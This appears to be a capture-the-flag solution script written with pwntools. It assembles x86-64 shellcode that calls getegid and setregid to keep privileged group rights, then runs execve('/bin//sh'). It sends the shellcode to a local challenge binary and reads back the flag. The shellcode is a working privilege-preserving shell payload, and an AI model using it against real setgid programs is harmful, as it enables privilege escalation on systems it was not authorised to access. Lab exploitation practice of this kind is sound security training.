from pwn import *
import re

context.arch = 'amd64'

# The first few instructions are calling getegid() using syscall 108,
#   then loading the value into RAX and causing the syscall, which is returned
#   into RAX.

# The next few instructions are executing setregid() to get the privileged shell.
#   It's done by moving the ID into RDI and RSI, then loading syscall 114
#   into RAX and executing it.

# Now I needed to put the string "/bin//sh" into memory so I pushed zero
#   into the stack first (clearing RDX first), then followed by loading the
#   string into RAX and pushing it to the stack, followed by moving the
#   current stack pointer (RSP) into RDI so the first arg points to the string.

# Now, RSI is cleared, followed by loading syscall 59 into RAX
#   in order for executing execve() and getting the shell.

shellcode = '''
    .att_syntax
    mov $108, %rax
    syscall

    mov %rax, %rdi
    mov %rax, %rsi
    mov $114, %rax
    syscall

    mov $0, %rdx
    push %rdx
    
    movabs $0x68732f2f6e69622f, %rax
    push %rax
    
    mov %rsp, %rdi
    mov $0, %rsi
    mov $59, %rax
    syscall
'''

shellcode_bytes = asm(shellcode)

with open('shellcode.bin', 'wb') as f:
    f.write(shellcode_bytes)

io = process('./shellcode-64')

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
